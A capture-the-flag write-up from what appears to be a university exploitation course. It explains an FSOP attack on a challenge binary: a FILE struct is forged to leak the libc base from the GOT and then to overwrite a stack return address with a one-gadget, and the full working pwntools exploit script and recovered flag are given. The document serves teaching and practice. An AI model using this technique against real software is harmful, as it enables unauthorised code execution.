![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/1478dd49-38b7-498d-b709-cc2254a2de26)

## Arbitrary read/write

Popping the binary into Binja, we see are pretty simple program.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/adf16909-db3e-4385-8aa0-0d65a77eb49a)

A `FILE` pointer is created, then `read` is called with the destination buffer at the same address.  This gives us full control over the contents of the `FILE` struct.  This happens twice.  After the first time, `fwrite` is called on the `FILE` pointer, and `fread` is called the second time.  Using FSOP, we have a full arbitrary read and write.  Combined with the stack leak at `0x4012eb`, we have everything we need for a Ret2OneGadget attack.

The first step is to leak LIBC.  This is done by modifying the `FILE` struct such that at the `fwrite` call, the function will write *to* `stdout` *from* the GOT.  Setting up our payload is fairly simple:

```py
# Mostly copied from Dr. O'Connor's demo script
def libc_leak():
    fp = FileStructure()
    fp.flags = 0x800
    fp._IO_read_end = e.got['printf']
    fp._IO_write_base = e.got['printf']
    fp._IO_write_ptr = e.got['printf'] + 8
    fp.fileno = constants.STDOUT_FILENO
    payload = bytes(fp)[0:118]
    log.info(f"FP to Leak e.got['printf'] ({hex(e.got['printf'])})")
    log.info(fp)
    p.send(payload)
    p.recvuntil(b'quitter')
    libc.address = int.from_bytes(p.recvline().strip()[:8], 'little') - libc.sym['printf']
    log.info(f"Leaked libc base: {hex(libc.address)}")
```

It was at this point that Dr. O'Connor informed me that there is a much simpler way to do things.  I implemented this much simpler way of doing things in the next function, which would use the call to `fread` to read *from* `stdin` *to* the top of the stack.  Effectively achieving ROP with only one return address.  The return address used here is a OneGadget from the provided version of LIBC.

```py
def ret2one(rsp):
    one_gadget = 0xe4159 + libc.address
    fp = FileStructure()
    payload = fp.read(addr=rsp, size=11)
    p.send(payload)
    sleep(0.5)
    p.sendline(p64(one_gadget) + b'\n')
```

The full script is as follows:

```py
#!/usr/bin/env python3

from pwn import *

context.terminal = ["tmux", "splitw", "-h"]
context.update(os='linux', arch='amd64')
e = ELF(args.BIN)

if args.LIBC:
    libc = ELF(args.LIBC)
else:
    libc = e.libc

r = ROP([e, libc])

gs = '''
b *0x4013c9
continue
'''

RHOST = ''
RPORT = ''

def start():
    if args.GDB:
        return gdb.debug(e.path, gdbscript=gs)
    elif args.REMOTE:
        return remote("cse4850-fsop-1.chals.io", 443, ssl=True, sni="cse4850-fsop-1.chals.io")
    else:
        return process(e.path)
p = start()

def libc_leak():
    fp = FileStructure()
    fp.flags = 0x800
    fp._IO_read_end = e.got['printf']
    fp._IO_write_base = e.got['printf']
    fp._IO_write_ptr = e.got['printf'] + 8
    fp.fileno = constants.STDOUT_FILENO
    payload = bytes(fp)[0:118]
    log.info(f"FP to Leak e.got['printf'] ({hex(e.got['printf'])})")
    log.info(fp)
    p.send(payload)
    p.recvuntil(b'quitter')
    libc.address = int.from_bytes(p.recvline().strip()[:8], 'little') - libc.sym['printf']
    log.info(f"Leaked libc base: {hex(libc.address)}")

def ret2one(rsp):
    one_gadget = 0xe4159 + libc.address
    fp = FileStructure()
    payload = fp.read(addr=rsp, size=11)
    p.send(payload)
    sleep(0.5)
    p.sendline(p64(one_gadget) + b'\n')

# Fun stuff goes here
p.recvuntil(b'Search within: ')
rsp = int(p.recvline().strip(), 16) + 0x118
log.info(f"RSP found at: {hex(rsp)}")

libc_leak()
sleep(0.5)
ret2one(rsp)

p.interactive()
```

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/fc843be0-7c8a-496b-b7ee-680cb50349c8)

**flag{tHis_1s_Ur_M0M3nT_and_ev3ry_s1ngl3_m1nute_you_sp3nd}**
